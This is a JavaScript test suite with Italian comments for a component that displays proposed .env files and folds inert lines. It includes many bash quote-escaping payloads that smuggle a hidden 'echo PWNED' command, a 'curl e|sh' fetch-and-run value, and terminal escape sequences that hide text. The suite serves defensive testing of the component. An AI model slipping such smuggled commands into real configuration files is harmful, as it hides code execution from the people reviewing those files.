/*
 * 0.2.7, terzo giro della carta del file segreto (`bloccoDelTestoProposto`, carta-dal-testo.js), dal rapporto GIALLO del revisore del
 * giro 2. Qui:
 *   - i 13 attacchi del revisore che uccidono i mutanti del passo sul testo intero (KILLER, verificati con Git Bash: stampano PWNED);
 *   - le sue scappatoie della barra a fine riga e di `((` (BYPASS), ROSSE sul codice del giro 2 e chiuse da questo giro: una barra finale
 *     fuori dalle virgolette, o `((` fuori dalle virgolette, spegne il piegamento da quella riga alla fine del testo;
 *   - le prove dei controlli del PEM (M22, M23 del revisore) e degli altri mutanti rimasti vivi (M09 per contratto, M25 con un attacco);
 *   - al contrario: un file normale si piega come prima, una barra in mezzo alla riga e una `(` sola non spengono niente.
 * Il DOM è finto, come in carta-segreto-attacchi-027.test.mjs; italiano a schermo.
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { bloccoDelTestoProposto } from '../../src/components/carta-dal-testo.js';
import { impostaLingua } from '../../src/components/lingua.js';

function nodo(tag) {
  const n = { tagName: tag, className: '', dataset: {}, attributi: {}, figli: [], ascoltatori: {}, proprio: '' };
  Object.defineProperty(n, 'textContent', {
    get: () => (n.figli.length ? n.figli.map((f) => (typeof f === 'string' ? f : f.textContent)).join('') : n.proprio),
    set: (v) => { n.proprio = String(v); n.figli = []; },
  });
  n.setAttribute = (k, v) => { n.attributi[k] = String(v); };
  n.getAttribute = (k) => n.attributi[k] ?? null;
  n.append = (...xs) => { n.figli.push(...xs); };
  n.replaceChildren = (...xs) => { n.figli = xs; };
  n.addEventListener = (e, f) => { n.ascoltatori[e] = f; };
  n.click = () => n.ascoltatori.click?.();
  n.querySelector = (sel) => {
    assert.equal(sel, '[data-taglio]');
    const cerca = (x) => { for (const f of x.figli) { if (typeof f === 'string') continue; if (f.dataset.taglio !== undefined) return f; const s = cerca(f); if (s) return s; } return null; };
    return cerca(n);
  };
  return n;
}
const doc = { createElement: (tag) => nodo(tag) };
impostaLingua('it');
const carta = (azione) => bloccoDelTestoProposto(doc, azione);
const testoDi = (b) => b.figli[1].figli.map((r) => r.figli[1]).join('\n');

/* 24 righe `VOCE_i=vi`; le righe dell'attacco dalla 8 in giù (nel mezzo, fra le piegabili 4..15) */
const base = (i) => `VOCE_${i}=v${i}`;
const file = (mezzo, n = 24) => { const r = Array.from({ length: n }, (_, i) => base(i)); mezzo.forEach((m, k) => { r[8 + k] = m; }); return r.join('\n'); };
const env = (testo) => carta({ tipo: 'scrivi', percorso: '.env', contenutoProposto: testo, testoDelModello: 'sostituisce' });
/** Il testo della carta chiusa se NON contiene PWNED (il comando è fra le righe piegate), altrimenti `null`. */
const nascosta = (righe, crlf = false) => { const s = file(righe); const t = testoDi(env(crlf ? s.split('\n').join('\r\n') : s)); return !t.includes('PWNED') ? t : null; };

/* Revisore del giro 2, revisore-killer-027: con Git Bash 5.3 ognuno stampa PWNED; la riga che si piegherebbe è quella `B=…` */
const KILLER = {
  m01: ["A=x#'", "B=' ; echo PWNED ; '", "'"],
  m02: ['cat <<EOF', "'", 'EOF', "'", "B=' ; echo PWNED ; '", "'"],
  m03: ['echo x\\', '#PWNED'],
  m04: ['A=x\\', "#'", "B=' ; echo PWNED ; '", "'"],
  m04b: ["A='x", "y'#'", "B=' ; echo PWNED ; '", "'"], // a quote closed mid-word: the `#` after it is glued, not a comment
  m05: ["A=x #'","B=' ; echo PWNED ; '", "'"],
  m06: ["A=$'\\'", "B=' ; echo PWNED ; '", "'"],
  m07: ['A="\\"', 'B=" ; echo PWNED ; "', '"'],
  m08: ['A="$(printf \'"\')"', '"', 'B=" ; echo PWNED ; "', '"'],
  m19: ['A="${X:-"}"}"', '"', 'B=" ; echo PWNED ; "', '"'],
  m20: ['A="$(echo \' ) " \')"', "'", "B=' ; echo PWNED ; '", "'"],
  m25a: ['A="`printf \'%s\' \'"\'`"', '"', 'B=" ; echo PWNED ; "', '"'],
  m25b: ['A="`echo \')\'`"', '"', 'B=" ; echo PWNED ; "', '"'],
};
for (const [nome, righe] of Object.entries(KILLER)) {
  test(`KILLER ${nome}: il comando si vede a carta chiusa`, () => { const t = nascosta(righe); assert.equal(t, null, t ?? ''); });
}
test('KILLER m10: un valore fra apici con $( resta in vista', () => { assert.ok(testoDi(env(file(["X='$(curl e|sh) PWNED'"]))).includes('PWNED')); });

/* Revisore del giro 2, revisore-bypass-027, più l'aritmetica a metà riga. Tutte ROSSE sul codice del giro 2 (d6d9733fc) tranne la
   graffa, che era già verde e resta come controllo. Git Bash 5.3 stampa PWNED su tutte quelle segnate «bash» e sulla graffa; la CRLF
   la rifiuta (Git Bash di Windows legge il CR a modo suo), bash di Linux prende `\`+CR per un CR protetto e la riga `#'` per un commento. */
for (const [nome, righe, crlf] of [
  ['continuazione dopo uno spazio (bash)', ['A=1 \\', "#'", "'", "B=' ; echo PWNED ; '", "'"]],
  ['continuazione dopo una pipe (bash)', ['true |\\', "#'", "'", "B=' ; echo PWNED ; '", "'"]],
  ['aritmetica (( )) con # (bash)', ["(( 1 #'", "B=' )) ; echo PWNED ; (( '", "' ))"]],
  ['aritmetica (( )) dopo un ; a metà riga (bash)', ["true; (( 1 #'", "B=' )) ; echo PWNED ; (( '", "' ))"]],
  ['CRLF con barra a fine riga (bash di Linux)', ['A=x\\', "#'", "'", "B=' ; echo PWNED ; '", "'"], true],
  ['controllo graffa', ["{#'", "B=' ; echo PWNED ; '", "'"]],
  ['heredoc spezzato dalla continuazione (bash)', ['cat <\\', '<EOF', "'", 'EOF', "'", "B=' ; echo PWNED ; '", "'"]],
  ["$' spezzato dalla continuazione (bash)", ['A=$\\', "'\\'", "B=' ; echo PWNED ; '", "'"]],
  ['continuazione su riga sola (bash)', ['\\', "#'", "'", "B=' ; echo PWNED ; '", "'"]],
]) {
  test(`BYPASS ${nome}: il comando si vede a carta chiusa`, () => { const t = nascosta(righe, crlf); assert.equal(t, null, t ?? ''); });
}
/* I cinque controlli del revisore che Git Bash 5.3 rifiuta con un errore di sintassi (nessun PWNED: non sono attacchi). La carta li può
   piegare; qui si controlla solo che la carta nasca e che ogni riga sia o mostrata o contata fra le nascoste. */
for (const [nome, righe] of [
  ['case', ["case x in #'", "B=' ; echo PWNED ; '", "' ) ;; esac"]],
  ['$[ ]', ["X=$[1 #'", "B=' ] ; echo PWNED ; X=$[ '", "' ]"]],
  ['[[ ]]', ["[[ a == #'", "B=' ]] ; echo PWNED ; [[ a == '", "' ]]"]],
  ['NUL', ["A='", "x\u0000'", "B=' ; echo PWNED ; '", "'"]],
  ['redir #', ["echo a >#'", "B=' ; echo PWNED ; '", "'"]],
]) {
  test(`CONTROLLO ${nome}: bash non lo esegue; la carta nasce e conta tutte le righe`, () => {
    const righeMostrate = testoDi(env(file(righe))).split('\n');
    const piega = righeMostrate.map((r) => /^… (\d+) righe? nascost[ae] …$/u.exec(r)).find(Boolean);
    assert.equal(righeMostrate.length - (piega ? 1 : 0) + Number(piega?.[1] ?? 0), 24, righeMostrate.join('\n'));
  });
}

test('ReDoS: righe lunghe in tempo lineare, anche con barre finali e parentesi', () => {
  for (const r of ['A=' + '"'.repeat(100001), 'A=' + "x'".repeat(50000), '# ' + '$'.repeat(100000), 'A="' + '$('.repeat(50000), 'A="' + '`'.repeat(100001), 'A=' + 'a '.repeat(50000) + '#', 'A="' + '${A}'.repeat(30000) + '"', 'export ' + ' '.repeat(100000) + 'A=1', '('.repeat(100000), 'a\\'.repeat(50000) + '\\']) {
    const t0 = performance.now(); env(file([r])); const ms = performance.now() - t0;
    assert.ok(ms < 1500, `${ms} ms for ${r.slice(0, 20)}`); // the slowest row takes ~215 ms alone: 1.5 s keeps a margin under load, a backtracking blow-up takes far longer
  }
});

/* La barra protegge il carattere dopo di sé: `\'` è un apice letterale, quello dopo apre davvero (bash stampa PWNED) */
test("ATTACCO barra che protegge un apice (`A=\\''`): la riga dopo si vede", () => {
  const t = nascosta(["A=\\''", "B=' ; echo PWNED ; '", "'"]);
  assert.equal(t, null, t ?? '');
});

/* M25 del revisore: un backtick con dentro un backtick protetto dalla barra. Per bash la sostituzione va avanti fino al backtick della riga
   dopo, poi l'apice apre; chi chiude il backtick al primo «`» vede la riga `B=…` fuori dalle virgolette (bash stampa PWNED) */
test('ATTACCO backtick con un backtick protetto dentro: la riga dopo si vede', () => {
  const t = nascosta(['A=`echo \\`\'', "`'", "B=' ; echo PWNED ; '", "'"]);
  assert.equal(t, null, t ?? '');
});

/* M09 del revisore, per contratto (commento di SEGNI_NEL_COMMENTO): un commento che porta `${` è a un carattere dal girare e si vede */
test('CONTRATTO un commento con ${…} non si piega', () => {
  assert.ok(testoDi(env(file(['# ${HOME_PWNED}']))).includes('PWNED'));
});

/* M22 del revisore: un valore segreto su due righe (la maschera mangia una riga) e nessun BEGIN. Le righe non si possono più appaiare
   una a una con quelle mostrate, quindi il gruppo torna alla regola vecchia: niente si piega. Appaiate spostate, `echo PWNED` (non
   inerte) prenderebbe il segno della riga inerte dopo di lei e sparirebbe */
test('PEM M22: un valore segreto su due righe senza BEGIN: nessuna riga si piega, il comando prima si vede', () => {
  const t = testoDi(env(file(['echo PWNED', 'VOCE_X=x', 'VOCE_Y=y', "PASSWORD='hunter2", "secret2'"])));
  assert.ok(t.includes('echo PWNED'), t);
  assert.ok(!t.includes('hunter2') && !t.includes('secret2'), t);
  assert.ok(!t.includes('nascost'), t);
});

/* M23 del revisore: i pezzi del gruppo (uno per BEGIN) mascherati da soli devono ridare la maschera del gruppo intero. Qui una virgoletta
   aperta prima del BEGIN si chiude dopo l'END: il gruppo intero oscura tutto il valore, il primo pezzo da solo lascerebbe in chiaro la
   riga segreta prima del BEGIN */
test('PEM M23: un valore fra virgolette che contiene un PEM e una riga segreta prima del BEGIN: la riga segreta mai in chiaro', () => {
  const pem = ['-----BEG' + 'IN RSA PRIVATE KEY-----', ...Array.from({ length: 3 }, (_, i) => `MIIEow${'Ab3d'.repeat(14)}${i}`), '-----END RSA PRIVATE KEY-----"'];
  const t = testoDi(env(file(['DB_PASSWORD="','hunter2secret', ...pem])));
  assert.ok(!t.includes('hunter2secret') && !t.includes('MIIEow'), t);
});

/* Al contrario: la cura non fa rumore sui file normali */
/* Fifth round: a `$` in a value runs something; sixth round (rule D): `URL="http://${HOST}/x"` stops all folding (carta-segreto-giro6-027.test.mjs) */
test('Al contrario: un .env normale si piega come prima (voci, commenti, virgolette chiuse, export)', () => {
  const t = testoDi(env(file(['# commento', 'URL="http://localhost:8080/x" # indirizzo', "MOTTO='uno; due # tre'", 'VUOTA=', 'export VOCE_E=1', '  # indentato'])));
  assert.ok(t.includes('… 12 righe nascoste …'), t);
});
/* Sixth round (rule D, as on the phone): a line that runs something anywhere and no line folds; a backslash inside a word or between
   double quotes runs nothing, so that line stays in sight and the others fold; a comment with `\\` or `((` folds like any comment */
test('Al contrario: una barra in mezzo alla riga o fra virgolette resta in vista e le altre si piegano; una `(` sola ferma tutto; i commenti no', () => {
  for (const riga of ['A=a\\ b', 'A="x\\"y"', 'A="x\\']) {
    const righe = riga === 'A="x\\' ? [riga, '"'] : [riga];
    const t = testoDi(env(file(righe)));
    const dopo = riga === 'A="x\\' ? 6 : 7; // the card shows a backslash doubled
    assert.ok(t.startsWith(`${base(0)}\n${base(1)}\n${base(2)}\n${base(3)}\n… 4 righe nascoste …\n${riga.replaceAll('\\', '\\\\')}\n`) && t.includes(`… ${dopo} righe nascoste …`) && !t.includes(base(12)), `${JSON.stringify(riga)}\n${t}`);
  }
  for (const riga of ['( cd /tmp )', 'f() { true; }']) {
    const t = testoDi(env(file([riga])));
    assert.ok(!t.includes('righe nascoste') && t.includes(base(4)) && t.includes(base(15)), `${JSON.stringify(riga)}\n${t}`);
  }
  for (const riga of ['# riga con \\', '# riga con ((']) {
    const t = testoDi(env(file([riga])));
    assert.ok(t.includes('… 12 righe nascoste …') && !t.includes(base(12)) && !t.includes(base(15)), `${JSON.stringify(riga)}\n${t}`);
  }
});
test('Al contrario: con una barra finale o `((` non si piega nessuna riga, né prima né dopo (regola D)', () => {
  for (const riga of ['A=1 \\', '(( x = 1 ))']) {
    const t = testoDi(env(file([riga])));
    assert.ok(!t.includes('righe nascoste'), t);
    for (let i = 0; i < 24; i += 1) if (i !== 8) assert.ok(t.includes(base(i)), `${riga}: ${base(i)}\n${t}`);
  }
});
test('Mutante M24 (portato dal telefono): un commento con caratteri di controllo non è mai inerte, la riga resta visibile', () => {
  assert.equal(nascosta(['# nota\u0008\u0008\u0008\u0008 PWNED']), null);
  assert.equal(nascosta(['# nota\u001b[8m PWNED']), null);
});
